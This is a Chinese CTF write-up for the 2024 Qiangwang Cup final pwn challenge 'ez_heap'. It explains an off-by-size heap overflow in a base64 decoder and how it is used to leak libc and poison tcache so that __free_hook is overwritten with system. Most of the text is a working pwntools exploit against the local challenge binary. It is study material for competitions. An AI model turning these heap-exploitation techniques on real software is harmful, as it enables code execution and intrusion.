---
赛事: 强网杯（第八届）
年份: 2024
阶段: 决赛（线下赛，2024-12-06 起，Jeopardy + RealWorld 双赛制）
题目: ez_heap
方向: Pwn
来源: https://xia0ji233.github.io/2024/12/08/qwb2024_final
抓取时间: 2026-12-13
完整度: 完整
---

# ez_heap（Pwn · 强网杯 2024 决赛（线下赛））

## 题面

线下赛 Pwn 题。菜单只有 **base64 编码 / 解码**两组增删查（改未实装）。
编码增按 `4 * len / 3 + 4` 分配，解码增按 `3 * len / 4` 分配。
目标：利用解码侧的堆溢出拿到 shell 读 flag。

## 分析

- 编码增：分配 `4 * len / 3 + 4` 字节，有余量；
- 解码增：只分配 `3 * len / 4` 字节 —— **输入长度不是 4 的倍数就会堆溢出**。

```c
void base64decode(char *a1, unsigned __int64 len, char *a3)
{
    ...
    while (1) {
        if (v16 >= len) break;
        *a3      = ... >> 16;
        a3[1]    = ... >> 8;
        a3[2]    = ...;
        a3 += 3;
    }
}
```

## 利用 / 解题步骤

### 溢出点

`add2(base64.b64encode(b'a'*0x19)[:-1])`：

- `0x19` 编码后 0x24 字节，去掉 1 字节变 0x23；
- 解码时按 `0x23 / 4 * 3 = 0x18` 分配 → 落到 **0x20** 的 chunk，而实际写入到 0x18 + 3 字节，顶块 size 被改成 `410061`。

根因在 `strchr`：查 base 表时遇到 `0x00` 会返回**字符串结尾指针**（`0x41`），`=` 也被当成 0，
于是 `YQ=` 解出来是 `61 00 41` —— 因此只需要溢出一个 `A` 字节就能改到 size，构造堆重叠。

### 泄 libc

```
add1(b'a'*0x400); add1(b'a'*0x80); free1(0)
add2(base64.b64encode(b'a'*0x9)); show2(0)
```

`libc_addr = (u64(p.recvuntil(b'\x7f')[-6:] + b'\0\0') & 0xFFFFFFFFFFFFFF000) - 0x1ed000`
（libc 地址最低 2 位十六进制为 0，`puts` 带不出来，需要多覆盖一字节。）

### tcache bin attack 拿 shell

`free2` 掉两个块，再 `edit` 后进块的 `fd`，把 `__free_hook` 写成 `system`，然后放一个 `/bin/sh` 进堆块触发。

## exp / 脚本

### base64decode 源码

```
unsigned __int64 __fastcall base64decode(char *a1, unsigned __int64 len, char *a3)
{
 
  v16 = 0LL;
 while ( 1 )
  {
 if ( v16 >= len )
 break;
 
    *a3 = ((v15 << 6) + (v14 << 12) + (v13 << 18) + v9) >> 16;
    a3[1] = ((v15 << 6) + (v14 << 12) + v9) >> 8;
    a3[2] = (v15 << 6) + v9;
    a3 += 3;
  }
 return result;
}
```

### 交互封装

```
def choice(i):
    p.sendlineafter('Enter your choice: ',str(i))
def add1(content):
    choice(1)
    p.sendafter(': ',content)
def add2(content):
    choice(2)
    p.sendafter(': ',content)
def free1(idx):
    choice(3)
    p.sendlineafter('idx:',str(idx))
def free2(idx):
    choice(4)
    p.sendlineafter('idx:',str(idx))
def show2(idx):
    choice(8)
    p.sendlineafter('idx:',str(idx))
```

### 关键溢出调用

```
add2(base64.b64encode(b'a'*0x19)[:-1])
```

### 泄 libc

```
add1(b'a'*0x400)
add1(b'a'*0x80)
free1(0)
add2(base64.b64encode(b'a'*0x9))
show2(0)
libc_addr=(u64(p.recvuntil(b'\x7f')[-6:]+b'\0\0')&0xFFFFFFFFFFFFFF000)-0x1ed000
success('libc_addr: '+hex(libc_addr))
```

### tcache 布置

```
add2(base64.b64encode(b'a'*0x30))
add2(b'a')
add2(b'a')
add2(b'a')
free2(4)
free2(3)
free2(1)
add2(base64.b64encode(b'\x00'*0x38)[:-1])
free2(2)
add2(base64.b64encode(b'a'*0x18+p64(0x21)+p64(libc_addr+libc.sym['__free_hook'])))
add2(base64.b64encode(b'/bin/sh\0'))
add2(base64.b64encode(p64(libc_addr+libc.sym['system'])))
free2(3)
```

### 完整 exp

```
from pwn import *
import base64
context.log_level='debug'
p=process('./pwn')

libc=ELF('./libc-2.31.so')
def choice(i):
    p.sendlineafter('Enter your choice: ',str(i))
def add1(content):
    choice(1)
    p.sendafter(': ',content)
def add2(content):
    choice(2)
    p.sendafter(': ',content)
def free1(idx):
    choice(3)
    p.sendlineafter('idx:',str(idx))
def free2(idx):
    choice(4)
    p.sendlineafter('idx:',str(idx))
def show2(idx):
    choice(8)
    p.sendlineafter('idx:',str(idx))

add1(b'a'*0x400)
add1(b'a'*0x80)
free1(0)
add2(base64.b64encode(b'a'*0x9))
show2(0)
libc_addr=(u64(p.recvuntil(b'\x7f')[-6:]+b'\0\0')&0xFFFFFFFFFFFFFF000)-0x1ed000
success('libc_addr: '+hex(libc_addr))

add2(base64.b64encode(b'a'*0x30))
add2(b'a')
add2(b'a')
add2(b'a')
free2(4)
free2(3)
free2(1)
add2(base64.b64encode(b'\x00'*0x38)[:-1])
free2(2)
add2(base64.b64encode(b'a'*0x18+p64(0x21)+p64(libc_addr+libc.sym['__free_hook'])))
add2(base64.b64encode(b'/bin/sh\0'))
add2(base64.b64encode(p64(libc_addr+libc.sym['system'])))
gdb.attach(p)
free2(3)
p.interactive()
```

## flag

原帖未贴 flag 明文；利用链完整。
